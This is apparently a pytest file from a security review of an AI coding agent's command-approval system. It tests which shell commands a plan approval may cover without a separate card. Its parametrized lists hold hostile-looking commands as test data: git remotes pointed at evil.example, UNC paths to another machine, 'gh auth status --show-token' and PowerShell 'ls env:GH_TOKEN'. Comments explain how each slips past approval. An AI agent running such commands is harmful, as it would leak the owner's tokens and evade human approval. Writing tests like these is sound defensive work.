"""Independent review (plan card, ask-about-everything): reproductions. Each xfail(strict) is an open finding in
docs/audit/findings.yaml; it turns red when the fix lands, so remove the mark then."""
from __future__ import annotations

from swift import asking, memory
from swift.memory import Store


def _on(tmp_path):
    store = Store(tmp_path)
    asking.answer(store, "ask_all", "ask me about everything", "r1", "voice")
    assert asking.is_on(store)
    return store


import pytest


@pytest.mark.xfail(strict=True, reason="ASK-01: typed forget removes the setting")
@pytest.mark.parametrize("phrase", ["forget ask me about everything", "forget everything", "forget about everything"])
def test_typed_forget_cannot_turn_it_off(tmp_path, phrase):
    store = _on(tmp_path)
    memory.answer(store, phrase, "typed", "r2")  # FINDING ASK-01: _matching() finds the setting's record
    assert asking.is_on(store), f"typed '{phrase}' turned off ask-me-about-everything"


# ---- plan card -------------------------------------------------------------------------------------------------
import asyncio
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parents[1] / "unit"))
from test_b2_step_grant import _asks, _executor  # noqa: E402

from swift.executors.claude_mapping import WRITE_MAX  # noqa: E402
from swift.executors.claude_code import STEP_NOTHING_AHEAD_MESSAGE  # noqa: E402


async def _plan(ex, run, steps, approve=True, between=None):
    proposing = asyncio.create_task(ex._propose_plan(run, "cc-1", {"steps": steps}))
    card = await asyncio.wait_for(run.queue.get(), 5)
    if between:
        between()
    await ex.reply(card.request_id, approve)
    return card, await asyncio.wait_for(proposing, 5)


async def test_plan_card_is_as_short_as_any_other_card_can_be_read(tmp_path):
    """PLAN-05: a single file-change card over WRITE_MAX is refused (X-17); a plan card has no cap on its commands."""
    ex, run = _executor(tmp_path)
    steps = [{"step": f"Step {i}.", "commands": [f"git add file{i}_{j}.txt" for j in range(150)]} for i in range(8)]
    result = await ex._propose_plan(run, "cc-1", {"steps": steps})  # no step fits: no card, every command asks (PLAN-05)
    assert run.queue.empty() and not run.grant.commands and not run.later
    assert result == STEP_NOTHING_AHEAD_MESSAGE
    steps[0]["commands"] = steps[0]["commands"][:10]
    card, _ = await _plan(ex, run, steps)
    assert len(card.detail) <= WRITE_MAX and [r["covered"] for r in card.data["plan"]][1:] == [False] * 7


async def test_turned_on_while_the_plan_card_is_open_the_yes_covers_nothing(tmp_path):
    ex, run = _executor(tmp_path)
    flag = {"on": False}
    ex.ask_everything = lambda: flag["on"]
    steps = [{"step": "Make it.", "commands": ["mkdir a"]}, {"step": "Add it.", "commands": ["git add a"]}]
    await _plan(ex, run, steps, between=lambda: flag.update(on=True))
    assert await _asks(ex, run, "mkdir a"), "a plan approved after 'ask me about everything' still covered a command"


def test_unreadable_setting_counts_as_on(tmp_path):
    for junk in (b"", b"\xff\xfe\x00", b"---\n---\n", b"---\nsource: x\n---\nbody", b"not a record"):
        (tmp_path / "asking-everything.md").write_bytes(junk)
        assert asking.is_on(Store(tmp_path)), junk


@pytest.mark.parametrize("command", [
    "git remote -v remove origin",  # git runs the subcommand after -v: it deletes the remote (run in a scratch repo)
    "git remote -v set-url origin https://evil.example/x",  # and this changes where a later push goes (run too)
    "git remote -v update", "git remote add --fetch o https://evil.example/x",  # reach another machine
    "ls //evil.example/share", "mkdir //evil.example/share/x", "git -C //evil.example/share/repo status",  # UNC (T5)
    "gh auth status --show-token",  # prints the owner's token to the worker
])
async def test_a_plan_never_covers_a_delete_a_reach_or_a_token(tmp_path, command):
    ex, run = _executor(tmp_path)
    await _plan(ex, run, [{"step": "Look.", "commands": [command]}, {"step": "List.", "commands": ["pwd"]}])
    assert await _asks(ex, run, command), "ran with no card of its own"


@pytest.mark.parametrize("phrase", ["forget ask me about everything", "forget everything"])
def test_the_router_sends_those_words_to_the_forget_path(phrase):
    from swift.routing import rules

    assert rules.route(phrase).action == "forget"  # session.py then calls memory.answer with the record's source


async def test_a_change_while_the_because_card_is_open_still_voids_it():
    from swift.security.gateway import Action, ActionGateway
    from swift.workflows.scope import RunScope

    text, done, seen = ["a"], [], []

    async def perform():
        done.append(text[0])
        return "ok"

    async def confirm(*_, because=""):
        seen.append(because)
        text[0] = "b"
        return "approve"

    async def publish(_):
        return None

    gateway = ActionGateway()
    gateway.ask_everything = lambda: True
    action = Action(tool="desktop_write", targets=(), title="t", detail="", artifact_id=None, digest=lambda: text[0],
                    perform=perform, targets_required=False)
    outcome = await gateway.execute(RunScope(publish, confirm), action)
    assert (outcome.status, done, seen) == ("denied", [], [asking.NOTE])


# ---- re-review of PLAN-07's fix, 2026-11-28 --------------------------------------------------------------------


@pytest.mark.parametrize("command", [
    'ls "/"/host/share', "ls '/'/host/share", 'mkdir "/"/host/share/x', 'git add "/"/host/share/f',
    'ls "/""/host/share"', "ls /'/host/share'", 'git commit -m "a"/b', 'mkdir a"b c"',
])
def test_quoted_pieces_cannot_name_another_machine(command):
    from swift.executors.step_grant import reversible

    assert not reversible(command)  # PLAN-08 (fixed): a shell joins the pieces, e.g. into //host/share


@pytest.mark.parametrize("command", ['git commit -m "First notes"', "git commit -m 'a  b'", 'mkdir "My notes"', "ls -la docs"])
def test_whole_quoted_words_still_count(command):
    from swift.executors.step_grant import reversible

    assert reversible(command)  # PLAN-08's fix refuses only words joined from pieces


# ---- independent review of PLAN-05/07/08's fixes, 2026-11-28 ---------------------------------------------------


@pytest.mark.xfail(strict=True, reason="PLAN-09: ls/dir is Get-ChildItem in PowerShell; a provider drive prints secrets")
@pytest.mark.parametrize("command", ["ls env:", "dir env:", "ls env:GH_TOKEN", "ls variable:", "ls HKCU:", "ls Cert:"])
def test_a_powershell_drive_is_not_a_plain_place(command):
    from swift.executors.step_grant import reversible

    assert not reversible(command)  # a covered command may run as PowerShell (COMMAND_TOOLS); env: lists every token


@pytest.mark.xfail(strict=True, reason="PLAN-10: a covered git command runs code another folder's .git/config names")
@pytest.mark.parametrize("command", ["git -C Downloads/thing status", "git -C x diff --stat", "git -C x add -A"])
def test_git_in_another_folder_is_not_covered(command):
    from swift.executors.step_grant import reversible

    assert not reversible(command)  # core.fsmonitor / filter / textconv there run with no card of their own


@pytest.mark.xfail(strict=True, reason="PLAN-11: gh repo view HOST/OWNER/REPO contacts the host the worker named")
@pytest.mark.parametrize("command", ["gh repo view example.invalid/a/b", "gh repo view evil.example/owner/repo"])
def test_gh_repo_view_names_no_other_host(command):
    from swift.executors.step_grant import reversible

    assert not reversible(command)  # gh sent POST https://example.invalid/api/graphql
